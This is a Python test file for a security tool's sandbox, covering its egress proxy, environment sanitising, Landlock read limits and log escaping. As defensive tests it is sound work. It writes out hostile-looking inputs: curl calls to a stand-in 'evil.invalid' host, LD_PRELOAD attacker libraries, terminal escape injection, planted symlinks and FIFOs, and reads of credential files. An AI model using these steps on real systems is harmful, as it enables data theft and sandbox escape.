                "MAKE_SOCK":    1 << 9,
                "MAKE_FIFO":    1 << 10,
                "MAKE_BLOCK":   1 << 11,
                "MAKE_SYM":     1 << 12,
            }
            for name, py_value in python_values.items():
                self.assertIn(name, kernel_values,
                              f"probe missing {name} — old kernel header?")
                self.assertEqual(
                    kernel_values[name], py_value,
                    f"Landlock constant {name}: kernel UAPI says "
                    f"{kernel_values[name]} but our code uses {py_value}. "
                    f"Silent-sandbox-breakage risk — update landlock.py."
                )


class TestE2EEgressProxy(unittest.TestCase):
    """use_egress_proxy: hostname allowlist, UDP block, event capture."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        # Each test resets the proxy singleton so host registrations
        # from earlier tests don't leak into later ones.
        from core.testing.proxy_scope import isolated_proxy_scope
        self.enterContext(isolated_proxy_scope())


    def test_denied_host_blocked_and_logged(self):
        """A host not in the allowlist must fail AND be recorded."""
        import shutil
        if not shutil.which("curl"):
            self.skipTest("curl not installed")
        r = sandbox_run(
            ["curl", "-sI", "--max-time", "5", "https://evil.invalid"],
            target="/tmp", output="/tmp",
            use_egress_proxy=True, proxy_hosts=["example.com"],
            capture_output=True, text=True, timeout=10,
            restrict_reads=True,
        )
        # curl exit 56 = CURLE_RECV_ERROR (proxy refused); anything non-zero
        # is acceptable — what matters is the proxy recorded the denial.
        self.assertNotEqual(r.returncode, 0)
        events = r.sandbox_info.get("proxy_events", [])
        denied = [e for e in events if e["result"] == "denied_host"]
        self.assertEqual(len(denied), 1,
                         f"expected 1 denied_host event, got {events}")
        self.assertEqual(denied[0]["host"], "evil.invalid")

    def test_allowed_host_succeeds(self):
        """Host in allowlist reaches the backend.

        github.com rather than example.com: this is the one test that
        asserts a SUCCESSFUL live fetch, and on corporate-proxy hosts
        the upstream proxy has its own allowlist — github.com is on
        it everywhere RAPTOR runs (the framework's own tooling needs
        it); example.com generally is not."""
        if not shutil.which("curl"):
            self.skipTest("curl not installed")
        # The egress proxy reads its upstream from the (scrubbed) env
        # at creation, so this live fetch needs DIRECT egress; on
        # proxy-only hosts skip loudly instead of timing out.
        from core.testing.live_network import direct_egress_skip_reason
        reason = direct_egress_skip_reason("github.com")
        if reason:
            self.skipTest(reason)
        r = sandbox_run(
            ["curl", "-sSI", "--max-time", "15", "--write-out",
             "%{stderr}\ncurl timings: dns=%{time_namelookup} connect=%{time_connect} "
             "tls=%{time_appconnect} first_byte=%{time_starttransfer} total=%{time_total} "
             "http=%{http_code} proxy_connect=%{http_connect}\n",
             "https://github.com"],
            target="/tmp", output="/tmp",
            use_egress_proxy=True, proxy_hosts=["github.com"],
            capture_output=True, text=True, timeout=20,
            restrict_reads=True,
        )
        events = r.sandbox_info.get("proxy_events", [])
        diagnostic = (
            f"curl exit={r.returncode}; stdout={r.stdout[:2000]!r}; "
            f"stderr={r.stderr[:2000]!r}; proxy_events={events[-8:]!r}"
        )
        self.assertEqual(r.returncode, 0, diagnostic)
        allowed = [e for e in events if e["result"] == "allowed"]
        self.assertGreaterEqual(len(allowed), 1,
                                f"expected at least 1 allowed event; {diagnostic}")

    def test_jvm_proxy_sysprops_injected(self):
        """JVM tools (Maven/Gradle) ignore HTTP(S)_PROXY env — the
        sandbox must also hand the child JAVA_TOOL_OPTIONS pointing
        the java.net proxy sysprops at the loopback egress proxy,
        with empty nonProxyHosts (mirror of NO_PROXY="")."""
        r = sandbox_run(
            ["/usr/bin/env"],
            target="/tmp", output="/tmp",
            use_egress_proxy=True, proxy_hosts=["example.com"],
            capture_output=True, text=True, timeout=10,
            restrict_reads=True,
        )
        self.assertEqual(r.returncode, 0, r.stderr[:200])
        env_lines = dict(
            line.split("=", 1) for line in r.stdout.splitlines()
            if "=" in line
        )
        https_proxy = env_lines.get("https_proxy", "")
        self.assertTrue(https_proxy.startswith("http://127.0.0.1:"),
                        f"https_proxy={https_proxy!r}")
        port = https_proxy.rsplit(":", 1)[1]
        jto = env_lines.get("JAVA_TOOL_OPTIONS", "")
        self.assertIn("-Dhttps.proxyHost=127.0.0.1", jto)
        self.assertIn(f"-Dhttps.proxyPort={port}", jto)
        self.assertIn(f"-Dhttp.proxyPort={port}", jto)
        self.assertIn("-Dhttp.nonProxyHosts=", jto)

    def test_env_None_treated_as_default(self):
        """env=None must not inherit os.environ wholesale.

        subprocess's default for env=None is "inherit os.environ". A
        caller writing `run(cmd, env=None)` (either explicitly or by
        passing through an opts dict whose env field defaults to None)
        would therefore bypass our sanitiser and leak LD_PRELOAD /
        BASH_ENV / GIT_SSH_COMMAND etc. from whatever shell invoked
        RAPTOR. The sandbox treats env=None as "no env kwarg" and
        applies get_safe_env() just like the omit-env path.
        """
        # Inject a dangerous var into the parent env so we can confirm
        # it does NOT reach the child.
        import os as _os
        _os.environ["LD_PRELOAD"] = "/would/be/dangerous.so"
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["env"],
                    target=out, output=out,
                    env=None,
                    capture_output=True, text=True, timeout=5,
                    restrict_reads=True,
                )
                self.assertEqual(r.returncode, 0)
                self.assertNotIn("LD_PRELOAD", r.stdout,
                                 "env=None leaked LD_PRELOAD from parent "
                                 "env into the sandboxed child")
        finally:
            _os.environ.pop("LD_PRELOAD", None)

    @pytest.mark.credential_free_process
    def test_caller_env_passes_through_verbatim(self):
        """Caller-supplied env= dict is NOT filtered by DANGEROUS_ENV_VARS.

        Callers legitimately set names from the blocklist as defensive
        neutralisers: `GIT_CONFIG_GLOBAL=/dev/null` isolates git from
        user config; `SSL_CERT_FILE=<path>` pins a specific CA bundle.
        Stripping them silently would defeat the caller's hardening.
        The allowlist-based `get_safe_env()` path catches accidental
        inheritance from `os.environ`; explicit `env=` is "you know
        what you're doing".

        Supplying env= logs at INFO so the override is auditable but
        not rejected.
        """
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["env"],
                target=out, output=out,
                env={
                    "PATH": "/usr/bin",
                    "HOME": out,
                    # Defensive neutraliser — setting GIT_CONFIG_GLOBAL
                    # to /dev/null is git hardening, not an attack.
                    "GIT_CONFIG_GLOBAL": "/dev/null",
                    "GIT_CONFIG_SYSTEM": "/dev/null",
                    "MY_LEGITIMATE_VAR": "kept",
                },
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(r.returncode, 0)
            self.assertIn("GIT_CONFIG_GLOBAL=/dev/null", r.stdout)
            self.assertIn("GIT_CONFIG_SYSTEM=/dev/null", r.stdout)
            self.assertIn("MY_LEGITIMATE_VAR=kept", r.stdout)

    @pytest.mark.credential_free_process
    def test_strict_env_keeps_only_exact_git_neutralisers(self):
        """Strict filtering keeps /dev/null pins but rejects overrides."""
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["env"], target=out, output=out,
                env={
                    "PATH": "/usr/bin",
                    "HOME": out,
                    "GIT_CONFIG_GLOBAL": "/dev/null",
                    "GIT_CONFIG_SYSTEM": "/tmp/attacker-config",
                    "LD_PRELOAD": "/tmp/attacker.so",
                },
                strict_env=True,
                capture_output=True, text=True, timeout=5,
                restrict_reads=True,
            )
            self.assertEqual(r.returncode, 0)
            self.assertIn("GIT_CONFIG_GLOBAL=/dev/null", r.stdout)
            self.assertNotIn("GIT_CONFIG_SYSTEM=", r.stdout)
            self.assertNotIn("LD_PRELOAD=", r.stdout)

    def test_run_untrusted_detaches_controlling_tty(self):
        """run_untrusted must put the child in a new session (setsid) so
        it has no controlling tty.

        Threat: if RAPTOR is launched interactively from a shell, the
        parent process group shares a controlling tty with the operator.
        A sandboxed child running inside that session can `open("/dev/tty",
        O_RDONLY)` — a magic file that always refers to the controlling
        tty regardless of stdin/stdout — and silently read operator
        keystrokes. TIOCSTI *injection* is blocked by seccomp, but
        READS aren't. setsid() promotes the child to session leader
        with no controlling tty; subsequent /dev/tty opens return ENXIO.

        Direct check: try to open /dev/tty and verify the kernel returns
        ENXIO (errno 6). This is the actual defence we care about and
        works regardless of whether the target runs under the pid-1 shim
        (pid=3, grandchild's setsid) or directly (pid=1 + Popen's
        start_new_session). Using a proxy like `pid==sid via ps` is
        unreliable because the subprocess sandbox path inherits the
        host's /proc mount, so /proc/<innerpid>/stat shows host-pid
        data (sid=0 for pids not present in the inner ns).
        """
        from core.sandbox import run_untrusted as _run_untrusted
        # `sh -c` + redirect from /dev/tty fails with ENXIO when there is
        # no controlling tty. Print errno name via python -c? No — python
        # isn't in restrict_reads default paths. Use /dev/tty open via sh
        # redirection; the shell's error message includes "No such device
        # or address" (ENXIO strerror) on Linux.
        with TemporaryDirectory() as out:
            r = _run_untrusted(
                # `exec 2>&1` at the start of sh -c redirects ALL later
                # output (including sh's own "cannot open" redirection
                # errors) to stdout, so we see the ENXIO strerror even
                # though cat never runs (sh fails the redirect before
                # execve'ing cat).
                ["sh", "-c", "exec 2>&1; cat </dev/tty; echo rc=$?"],
                target=out, output=out,
                capture_output=True, text=True, timeout=5,
            )
            combined = (r.stdout or "") + (r.stderr or "")
            # Accept either strerror form: "No such device or address"
            # (ENXIO — the success signal — setsid detached the tty)
            # or "No such file" if /dev/tty is absent from the minimal
            # mount-ns. Either way, the child cannot read the operator's
            # tty — the sandbox's intent is upheld.
            self.assertTrue(
                "No such device" in combined
                or "No such file" in combined,
                f"child appears to have a controlling tty "
                f"(setsid not applied): {combined[:200]!r}",
            )

    def test_rejects_shell_true(self):
        """shell=True must be rejected — sandbox bootstrap silently
        malfunctions because subprocess reinterprets argv into
        `sh -c argv[0] argv[1:]` which mangles the `unshare ... -- cmd`
        structure. Also a shell-injection surface for any caller that
        later lets an attacker influence the command string.
        """
        with TemporaryDirectory() as out:
            with self.assertRaises(TypeError) as ctx:
                sandbox_run(
                    "echo hello",
                    target=out, output=out,
                    shell=True,
                    capture_output=True, text=True, timeout=3,
                    restrict_reads=True,
                )
            self.assertIn("shell=True", str(ctx.exception))

    @isolated_cli_logging(logger_names=("core.sandbox.context",))
    def test_cmd_display_sanitises_control_chars_in_argv(self):
        """Filename args from a target repo reach logger.info via cmd_display.

        Threat: attacker-controlled target repo contains a file named
        `evil\\x1b[31m_.c`. When RAPTOR compiles/scans that file in a
        sandbox, the filename goes into argv. Without sanitisation,
        `logger.info(f"Sandbox (...): {cmd_display}")` prints the ESC
        verbatim, letting the repo author inject ANSI escape sequences
        into operator terminal output — colour flips, title changes,
        cursor moves that forge prior log lines.
        """
        import io
        import logging
        ctx_logger = logging.getLogger("core.sandbox.context")
        with io.StringIO() as handler_buf, owned_log_handler(
            ctx_logger, logging.StreamHandler(handler_buf), level=logging.DEBUG,
        ):
            ctx_logger.setLevel(logging.DEBUG)
            with TemporaryDirectory() as out:
                evil = f"{out}/evil\x1b[31m_name.txt"
                # The command will fail (file doesn't exist) but we just
                # need the log line to be emitted.
                sandbox_run(
                    ["cat", evil],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=3,
                    restrict_reads=True,
                )
            logged = handler_buf.getvalue()
            self.assertNotIn("\x1b[31m", logged,
                             "cmd_display leaked a raw ESC into logger output")
            self.assertIn("\\x1b", logged,
                          "expected ESC to be escaped as \\x1b in log output")

    @isolated_cli_logging(logger_names=("core.sandbox.observe",))
    def test_asan_bug_type_sanitises_control_chars(self):
        """ASAN `bug_type` field comes from attacker-influenced stderr —
        crafted output `ERROR: AddressSanitizer: \\x1b[31mtype` would
        otherwise inject ESC into the logger via `_interpret_result`.
        Fix is a printable-char filter; this pins it.
        """
        import io
        import logging
        import subprocess

        from core.sandbox.observe import _interpret_result

        obs_logger = logging.getLogger("core.sandbox.observe")
        with io.StringIO() as handler_buf, owned_log_handler(
            obs_logger, logging.StreamHandler(handler_buf), level=logging.DEBUG,
        ):
            obs_logger.setLevel(logging.DEBUG)
            # Fake a CompletedProcess with ASAN-looking stderr that
            # contains an ESC in the bug type.
            fake = subprocess.CompletedProcess(
                args=["target"], returncode=1,
                stdout=b"",
                stderr=b"ERROR: AddressSanitizer: \x1b[31mheap-overflow\n",
            )
            _interpret_result(fake, "target_cmd")
            logged = handler_buf.getvalue()
            self.assertNotIn("\x1b[31m", logged,
                             "ASAN bug_type leaked raw ESC into logger")
            # Also check the evidence_items entry
            self.assertIn("\\x1b", fake.sandbox_info["evidence"],
                          "evidence field should have escaped the ESC")

    def test_proxy_rejects_control_chars_in_connect_target(self):
        """Reject CONNECT targets containing control characters.

        A sandboxed child could send `CONNECT \\x1b[31mFAKE\\x1b[0m:443`
        and have ESC sequences echoed into the proxy's log output via
        the `logger.warning(f"... DENY {host}:{port} ...")` path, enabling
        terminal-escape injection: colour changes, window-title spoofing,
        or cursor-movement to overwrite prior lines with forged "allowed"
        entries. The proxy rejects these at CONNECT-parse time.
        """
        import socket as _socket

        from core.sandbox.proxy import _reset_for_tests, get_proxy
        try:
            _reset_for_tests()
            p = get_proxy(["allowed.example.com"])
            s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
            try:
                s.settimeout(5)
                s.connect(("127.0.0.1", p.port))
                # ESC (0x1b) embedded in the CONNECT target
                s.sendall(b"CONNECT \x1b[31mEVIL:443 HTTP/1.1\r\n\r\n")
                resp = b""
                while b"\r\n\r\n" not in resp and len(resp) < 1024:
                    chunk = s.recv(1024)
                    if not chunk:
                        break
                    resp += chunk
                self.assertIn(b"400 Bad Request", resp,
                              f"control-char CONNECT should be rejected; "
                              f"got {resp!r}")
            finally:
                s.close()
        finally:
            _reset_for_tests()

    def test_fake_home_refuses_symlinked_home_dir(self):
        """fake_home must refuse to materialise over a pre-existing
        symlink at `{output}/.home`.

        Threat: a sandboxed child has write access to {output} and can
        rmdir `.home/*` (all empty by default) + rmdir `.home`, then
        plant `.home` as a symlink to any user-writable directory. On
        the NEXT sandbox() call that uses the same output, the parent's
        os.makedirs for `.config` / `.cache` / `.local/share` /
        `.local/state` would resolve through the symlink and create
        those dirs under the attacker's target — a bounded but real
        "parent-side writes outside the sandbox" escape. Fix is an
        lstat check that refuses to proceed.
        """
        from core.sandbox import run_untrusted
        with TemporaryDirectory() as out:
            victim = Path(out) / "outside_the_sandbox"
            victim.mkdir()
            os.symlink(str(victim), str(Path(out) / ".home"))

            with self.assertRaises(ValueError) as ctx:
                run_untrusted(
                    ["true"],
                    target=out, output=out,
                    capture_output=True, text=True, timeout=5,
                )
            self.assertIn("not a regular directory", str(ctx.exception))

            # And critically, no parent-side dirs were created under the
            # victim (i.e. the makedirs loop never ran).
            self.assertEqual(list(victim.iterdir()), [],
                             "victim dir should still be empty — parent "
                             "created subdirs through the symlink")

    def test_proxy_events_jsonl_resists_fifo_dos(self):
        """Parent must not block indefinitely on a child-planted FIFO.

        Threat: sandboxed child plants a FIFO (mkfifo) at
        {output}/proxy-events.jsonl. Parent's post-sandbox write without
        O_NONBLOCK blocks forever on the open(O_WRONLY|O_APPEND) call —
        DoS against any RAPTOR caller that later reuses the output dir.
        Fix: open with O_NONBLOCK + O_NOFOLLOW and fstat-verify S_ISREG
        before writing; skip persistence otherwise.

        This test pins that the sandbox call completes (does not hang).
        """
        import shutil
        if not shutil.which("curl"):
            self.skipTest("curl not installed")
        with TemporaryDirectory() as out:
            os.mkfifo(os.path.join(out, "proxy-events.jsonl"))
            # Use a short timeout on the sandbox call — if the parent
            # still blocked we'd hit the subprocess timeout, not the
            # unittest one.
            r = sandbox_run(
                ["curl", "-sI", "--max-time", "2",
                 "https://never-allowed.invalid"],
                target=out, output=out,
                use_egress_proxy=True, proxy_hosts=["allowed.example.com"],
                capture_output=True, text=True, timeout=8,
                restrict_reads=True,
            )
            # Success criterion: we got here at all (no hang). The
            # curl rc doesn't matter; what matters is the post-sandbox
            # persistence returned instead of blocking.
            self.assertIsNotNone(r)

    def test_proxy_flood_does_not_lose_earlier_events(self):
        """Per-sandbox buffer survives a CONNECT flood.

        Regression for the old shared-deque design: an attacker child
        could make >1024 CONNECTs to allow-listed hosts AFTER an
        attack attempt to an unlisted host, pushing the denied-host
        event out of the 1024-entry ring buffer before the sandbox
        exited and flushed to file. The attack was still blocked by
        the proxy at the time, but post-mortem audit lost the record.

        Per-sandbox registration eliminates this: each sandbox's
        buffer grows independently, and other concurrent activity
        can't crowd it out. This test directly exercises the proxy's
        register/unregister API with a high event count and verifies
        every event survives.
        """
        from core.sandbox.proxy import _reset_for_tests, get_proxy
        try:
            _reset_for_tests()
            p = get_proxy(["probe.test"])
            token = p.register_sandbox(caller_label="flood-probe")
            # Fabricate 2000 events directly — we're testing the buffer
            # semantics, not the actual TCP path (that path is covered
            # by the other integration tests).
            for i in range(2000):
                p._record({
                    "t": float(i), "host": f"h{i}.test", "port": 443,
                    "result": "allowed", "reason": None,
                    "resolved_ip": "93.184.216.34",
                    "bytes_c2u": 0, "bytes_u2c": 0, "duration": 0.0,
                })
            events = p.unregister_sandbox(token)
            self.assertEqual(len(events), 2000,
                             f"lost events in flood: got {len(events)}, "
                             f"expected 2000")
            # First and last events must be present — not just the tail.
            self.assertEqual(events[0]["host"], "h0.test")
            self.assertEqual(events[-1]["host"], "h1999.test")
            # caller_label stamped on every event.
            self.assertTrue(all(e["caller"] == "flood-probe" for e in events))
        finally:
            _reset_for_tests()

    def test_proxy_concurrent_sandboxes_each_see_all_events(self):
        """Concurrent register_sandbox() registrations each receive a
        full copy of each event. No attribution mixing within a single
        sandbox's buffer beyond what its own registration window sees.
        """
        from core.sandbox.proxy import _reset_for_tests, get_proxy
        try:
            _reset_for_tests()
            p = get_proxy(["probe.test"])
            t_a = p.register_sandbox(caller_label="A")
            t_b = p.register_sandbox(caller_label="B")
            for i in range(3):
                p._record({
                    "t": float(i), "host": f"h{i}.test", "port": 443,
                    "result": "allowed", "reason": None,
                    "resolved_ip": "1.2.3.4",
                    "bytes_c2u": 0, "bytes_u2c": 0, "duration": 0.0,
                })
            events_a = p.unregister_sandbox(t_a)
            events_b = p.unregister_sandbox(t_b)
            self.assertEqual(len(events_a), 3)
            self.assertEqual(len(events_b), 3)
            self.assertTrue(all(e["caller"] == "A" for e in events_a))
            self.assertTrue(all(e["caller"] == "B" for e in events_b))
            # Different dict instances — mutating one buffer's event
            # doesn't leak into the other's.
            events_a[0]["host"] = "mutated"
            self.assertNotEqual(events_b[0]["host"], "mutated")
        finally:
            _reset_for_tests()

    def test_proxy_unregister_unknown_token_is_idempotent(self):
        """Unregistering a nonexistent token returns [] (no exception).
        Callers in finally blocks can call unregister_sandbox()
        unconditionally without guarding against partial registration.
        """
        from core.sandbox.proxy import _reset_for_tests, get_proxy
        try:
            _reset_for_tests()
            p = get_proxy(["probe.test"])
            self.assertEqual(p.unregister_sandbox(99999), [])
            # Real token, unregistered twice — second is idempotent.
            token = p.register_sandbox()
            _ = p.unregister_sandbox(token)
            self.assertEqual(p.unregister_sandbox(token), [])
        finally:
            _reset_for_tests()

    def test_proxy_events_jsonl_resists_symlink_toctou(self):
        """Parent-side proxy-events.jsonl persistence must not follow a
        child-planted symlink.

        A sandboxed child with write access to {output} could pre-plant
        {output}/proxy-events.jsonl as a symlink to any user-writable
        file — ~/.bashrc, an authorized_keys-like file, a daemon log.
        Parent's post-sandbox append would then write attacker-influenced
        JSON outside the sandbox boundary. Fixed by opening the log with
        O_NOFOLLOW.

        This test pins that the post-sandbox write fails when the target
        is a symlink, and leaves the symlink target untouched.
        """
        with TemporaryDirectory() as out:
            # Canary file outside `out` that the child is supposed to NOT
            # be able to write through the sandbox.
            canary = Path(out) / "canary_outside.txt"
            canary.write_text("CANARY-ORIGINAL\n")

            # Pre-plant the symlink inside `out` — simulating what a
            # compromised child would do during a prior run.
            symlink_path = Path(out) / "proxy-events.jsonl"
            os.symlink(str(canary), str(symlink_path))

            # Generate at least one proxy event so the persistence path
            # is exercised (denied host = one event).
            import shutil
            if not shutil.which("curl"):
                self.skipTest("curl not installed")
            sandbox_run(
                ["curl", "-sI", "--max-time", "3", "https://evil.invalid"],
                target=out, output=out,
                use_egress_proxy=True, proxy_hosts=["example.com"],
                capture_output=True, text=True, timeout=10,
                restrict_reads=True,
            )

            # The symlink target MUST be unchanged.
            self.assertEqual(canary.read_text(), "CANARY-ORIGINAL\n",
                             "parent followed the symlink and appended to the "
                             "canary file — O_NOFOLLOW missing on the "
                             "proxy-events.jsonl write")

    def test_udp_contained_in_proxy_mode(self):
        """DNS/UDP exfil is closed on BOTH proxy tiers, by different
        mechanisms. netns tier (default where the capability exists):
        UDP sockets may be CREATED — that is the point, gradle-class
        tools need a loopback UDP socket at startup — but an external
        send has no route out of the empty namespace. landlock_tcp
        tier (no netns): seccomp denies AF_INET SOCK_DGRAM creation
        outright."""
        probe = (
            "import socket, errno\n"
            "try:\n"
            "    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
            "except OSError as e:\n"
            "    print('CREATE-DENIED', errno.errorcode.get(e.errno, e.errno))\n"
            "else:\n"
            "    print('CREATE-OK')\n"
            "    try:\n"
            "        u.sendto(b'x', ('192.0.2.1', 53))\n"
            "        print('EXTERNAL-SEND-OK')\n"
            "    except OSError as e:\n"
            "        print('EXTERNAL-SEND-DENIED',\n"
            "              errno.errorcode.get(e.errno, e.errno))\n"
        )
        with TemporaryDirectory() as d:
            r = sandbox_run(
                ["/usr/bin/python3", "-c", probe],
                target=d, output=d,
                use_egress_proxy=True, proxy_hosts=["example.com"],
                capture_output=True, text=True, timeout=15,
                restrict_reads=True,
            )
            tier = r.sandbox_info.get("proxy_enforcement")
            if tier == "netns":
                self.assertIn("CREATE-OK", r.stdout,
                              f"netns tier must allow UDP socket "
                              f"creation (gradle): {r.stdout!r}")
                self.assertIn("EXTERNAL-SEND-DENIED", r.stdout,
                              f"external UDP must have no route out "
                              f"of the empty netns: {r.stdout!r}")
                self.assertNotIn("EXTERNAL-SEND-OK", r.stdout)
            else:
                self.assertIn("CREATE-DENIED", r.stdout,
                              f"landlock_tcp tier must seccomp-deny "
                              f"UDP creation: {r.stdout!r}")


class TestE2ELandlockReadRestriction(unittest.TestCase):
    """restrict_reads=True: credential-file protection."""

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")

    def test_home_file_blocked(self):
        """Files under $HOME are NOT in the default read allowlist — denied.

        Two layers both close this: Landlock (read-allowlist) denies with
        EACCES (Permission denied), while mount-ns isolation leaves /home
        absent from the sandbox's rootfs entirely (ENOENT, "No such file").
        Either outcome = defense worked; accept both.
        """
        restricted_file = _home_scratch_path(".raptor_readrestrict_test")
        restricted_file.write_text("SECRET-CREDENTIAL\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["cat", str(restricted_file)],
                    target=out, output=out,
                    restrict_reads=True,
                    capture_output=True, text=True, timeout=5,
                )
                self.assertNotEqual(r.returncode, 0,
                                    "read of $HOME file should have failed")
                self.assertNotIn("SECRET-CREDENTIAL", r.stdout,
                                 "credential leaked through restrict_reads")
                denied = ("Permission denied" in r.stderr
                          or "No such file" in r.stderr)
                self.assertTrue(denied,
                                f"expected EACCES or ENOENT, got stderr={r.stderr!r}")
        finally:
            try:
                restricted_file.unlink()
            except OSError:
                pass

    def test_system_file_allowed(self):
        """System dirs (/etc, /usr, /lib, ...) in default allowlist — readable."""
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["cat", "/etc/os-release"],
                target=out, output=out,
                restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(r.returncode, 0)
            self.assertIn("PRETTY_NAME", r.stdout)

    def test_gcc_compiles_with_restrict_reads(self):
        """gcc needs /usr/include + /lib — both in default allowlist."""
        import shutil
        if not shutil.which("gcc"):
            self.skipTest("gcc not installed")
        with TemporaryDirectory() as out:
            src = Path(out) / "t.c"
            src.write_text("#include <stdio.h>\nint main(void){return 0;}\n")
            bin_path = Path(out) / "t"
            r = sandbox_run(
                ["gcc", str(src), "-o", str(bin_path)],
                target=out, output=out,
                restrict_reads=True,
                capture_output=True, text=True, timeout=15,
            )
            self.assertEqual(r.returncode, 0,
                             f"gcc should still work with restrict_reads=True; "
                             f"stderr={r.stderr[:200]!r}")
            self.assertTrue(bin_path.exists())

    @pytest.mark.credential_free_process
    def test_skip_mount_ns_keeps_restrict_reads(self):
        """skip_mount_ns=True must NOT demote restrict_reads.

        Pre-fix, the spawn path forced restrict_reads=False whenever
        skip_mount_ns was set, on the (wrong) theory that the Landlock
        read allowlist needs a mount tree. frida's wrapper passes
        skip_mount_ns=True + restrict_reads=True, so its read
        protection silently vanished on mount-capable hosts. The
        Landlock preexec enforces the same system-dirs allowlist with
        no bind tree; $HOME must stay denied, and sandbox_info must
        report both restrict_reads and the absent mount tree
        truthfully.
        """
        restricted_file = _home_scratch_path(".raptor_skipmnt_rr_test")
        restricted_file.write_text("SECRET-CREDENTIAL\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["cat", str(restricted_file)],
                    target=out, output=out,
                    restrict_reads=True,
                    skip_mount_ns=True,
                    capture_output=True, text=True, timeout=5,
                )
                self.assertNotEqual(
                    r.returncode, 0,
                    "read of $HOME file should fail under "
                    "skip_mount_ns + restrict_reads")
                self.assertNotIn(
                    "SECRET-CREDENTIAL", r.stdout,
                    "credential leaked: skip_mount_ns demoted "
                    "restrict_reads")
                self.assertTrue(
                    r.sandbox_info.get("restrict_reads"),
                    "sandbox_info must report restrict_reads enforced")
                self.assertFalse(
                    r.sandbox_info.get("mount_ns_active"),
                    "skip_mount_ns child has no bind tree — "
                    "mount_ns_active must be False")
        finally:
            try:
                restricted_file.unlink()
            except OSError:
                pass

    def test_dev_shm_blocked_under_restrict_reads(self):
        """/dev/shm must NOT be readable under restrict_reads.

        On hosts without mount-ns (Ubuntu 24.04+ with apparmor
        restricting unprivileged userns), /dev/shm is a tmpfs shared
        across all same-UID processes. Granting /dev wholesale in the
        read-allowlist would let a sandboxed attacker read secrets
        another app wrote to /dev/shm (e.g. gnome-keyring session
        tokens, pulseaudio cookies). Specific safe /dev files
        (null/zero/random/urandom/full/tty) are granted individually
        via per-file path_beneath rules instead.
        """
        restricted_shm = "/dev/shm/.raptor_e2e_shm_test"
        with open(restricted_shm, "w") as f:
            f.write("SECRET-IN-DEV-SHM\n")
        try:
            with TemporaryDirectory() as out:
                r = sandbox_run(
                    ["cat", restricted_shm],
                    target=out, output=out,
                    restrict_reads=True,
                    capture_output=True, text=True, timeout=5,
                )
                self.assertNotEqual(r.returncode, 0,
                                    "read of /dev/shm file should have failed")
                self.assertNotIn("SECRET-IN-DEV-SHM", r.stdout,
                                 "dev/shm leaked past restrict_reads")
                # Denial mode depends on the engaged layer: Landlock-
                # only hosts report EACCES; with mount-ns the sandbox
                # serves a fresh /dev, so the host file simply does
                # not exist (ENOENT) — same non-leak guarantee.
                self.assertTrue(
                    "Permission denied" in r.stderr
                    or "No such file" in r.stderr,
                    f"expected EACCES or ENOENT; got {r.stderr!r}",
                )
        finally:
            try:
                os.unlink(restricted_shm)
            except OSError:
                pass

    def test_dev_safe_files_still_readable_under_restrict_reads(self):
        """Per-file /dev rules keep the safe set readable while /dev/shm
        is denied. /dev/urandom is the critical one — libc / crypto init
        may read it on interpreter startup.
        """
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["head", "-c", "16", "/dev/urandom"],
                target=out, output=out,
                restrict_reads=True,
                capture_output=False, timeout=5,
            )
            self.assertEqual(r.returncode, 0,
                             "read of /dev/urandom should succeed")

    @pytest.mark.credential_free_process
    def test_proc_self_maps_readable_through_subprocess_fork(self):
        """/proc/self/maps must remain readable across intra-sandbox forks.

        Regression: an earlier attempt narrowed /proc to /proc/self in
        the read allowlist, which bound the Landlock rule to the preexec
        child's pid-specific inode. Subprocesses spawned inside the
        sandbox (sh → cmd, make → cc, etc.) had different pids and
        therefore different /proc/<pid>/ inodes, breaking ASAN/IFUNC
        resolvers that read their own /proc/self/maps. The current
        approach keeps /proc wholesale and blocks cross-process leaks
        via PID namespace instead; this test pins that intra-sandbox
        /proc access still works.
        """
        with TemporaryDirectory() as out:
            r = sandbox_run(
                ["sh", "-c", "head -c 64 /proc/self/maps"],
                target=out, output=out,
                restrict_reads=True,
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(r.returncode, 0,
                             f"subprocess /proc/self/maps read failed — "
                             f"/proc allowlist likely narrowed to a pid-"
                             f"specific inode. stderr={r.stderr[:200]!r}")

    def test_proc_host_pid_environ_blocked_under_restrict_reads(self):
        """Host-PID /proc/<pid>/environ must not be readable from sandbox.

        Without a PID-namespace unshare (no block_network, no mount-ns)
        the child shares the host PID namespace, so host pids stay
        visible and /proc/<host_pid>/environ of any same-UID host
        process — the parent RAPTOR process's env (ANTHROPIC_API_KEY,
        SSH creds, etc) included — is one read away. On Landlock-capable
        kernels the sandbox's own Landlock ptrace scoping still denies
        that read (the target is outside the sandbox domain), but on a
        Landlock-less kernel nothing does: Yama gates only ptrace
        ATTACH-mode checks, never the READ check environ opens use.

        The fix: restrict_reads=True triggers a PID-namespace unshare,
        so the probed host pid does not EXIST inside the sandbox — the
        read gets ENOENT from pid hiding, independent of any LSM, even
        though /proc is wholesale allowlisted at the Landlock layer.

        Uses sandbox() with block_network=False so only the PID-ns path
        is exercised (not the net-ns fallback).

        Two truthful gates guard the oracle (both from
        core.sandbox.tests.capability):

        * When the namespace backend cannot engage at all, the sandbox
          runs Landlock-only and there is no PID-namespace hiding to
          guard — host pids stay visible, and the environ denial that
          remains comes from the sandbox's Landlock ptrace scoping
          (pinned separately by
          test_environ_confidentiality_under_landlock_only_demotion),
          not from the mechanism this test regresses. Skip with the
          posture named.
        * When this test itself runs inside a nested pid namespace
          (an unshare-wrapped battery), its own pid can be small
          enough to be RE-ALLOCATED inside the sandbox's fresh pid
          namespace — /proc/<own-pid> then names the sandbox's own
          init shim, whose environ image mirrors the parent's (with
          credential values zeroed), so the read "succeeding" is a
          pid collision, not a host leak, and the oracle is
          unfalsifiable. Skip with the collision named.
        """
